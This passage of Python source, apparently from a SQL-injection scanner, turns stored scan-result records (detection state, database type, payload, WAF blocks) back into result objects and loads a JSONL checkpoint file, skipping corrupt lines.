        state=d.get("state", "CLEAN"),
        detection=d.get("detection"),
        dbms=d.get("dbms"),
        payload=d.get("payload"),
        evidence=list(d.get("evidence") or []),
        attempts=attempts,
        ctx_prefix=d.get("ctx_prefix"),
        ctx_quote=d.get("ctx_quote"),
        blocked=bool(d.get("blocked", False)),
        blocked_payload=d.get("blocked_payload"),
        waf_blocks=int(d.get("waf_blocks", 0) or 0),
    )


def load_results_jsonl(path: str | Path) -> dict[str, PointResult]:
    """Read scan-results.jsonl (checkpoint file) into point_id -> PointResult.

    Truncated/corrupt lines (crash mid-write) are ignored.
    """
    out: dict[str, PointResult] = {}
    with open(path, encoding="utf-8") as fh:
        for line in fh:
            line = line.strip()
            if not line:
                continue
            try:
                r = result_from_dict(json.loads(line))
            except Exception:
                continue
            out[r.point_id] = r
    return out
